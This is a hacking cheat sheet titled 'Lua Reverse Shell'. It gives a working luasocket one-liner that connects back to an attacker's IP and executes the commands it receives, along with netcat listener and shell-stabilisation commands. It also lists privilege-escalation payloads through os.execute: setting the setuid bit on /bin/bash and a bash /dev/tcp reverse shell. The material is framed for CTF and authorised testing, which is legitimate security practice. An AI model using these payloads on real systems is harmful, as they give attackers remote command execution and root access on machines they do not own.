# Lua Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

Niche, but it shows up on embedded targets, game servers, and anything scripting with Lua. It depends on the `socket` module (luasocket).

## Usage
Fill in your local IP (tun0 on HTB/THM) and port, then run the one-liner on the target. Swap `lua5.1` for whatever version the box has.

```lua
lua5.1 -e 'local s=require("socket");local t=s.tcp();t:connect("IP",PORT);while true do local c=t:receive();local f=io.popen(c,"r");local o=f:read("*a");f:close();t:send(o);end'
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

## Stabilization
This loop is non-interactive and cannot be upgraded in place. Use it to fire a cleaner shell at a second listener, then stabilize that one.

1. Start a second listener locally on another port.

```bash
nc -lvnp PORT2
```

2. Through the Lua shell, run a proper payload, for example the Bash or Python one-liner, pointed at `PORT2`.

3. On the new session, spawn a pty on the target.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

4. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

5. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.

## Injection variant (privilege escalation)

When a `.lua` config or script runs as root, or you reach a Redis `EVAL`, use one of these.

Inside a lua script run as root:

```lua
os.execute('chmod +s /bin/bash')
```

Local shell when a terminal is attached:

```lua
os.execute('/bin/bash')
```

Reverse shell:

```lua
os.execute('bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"')
```
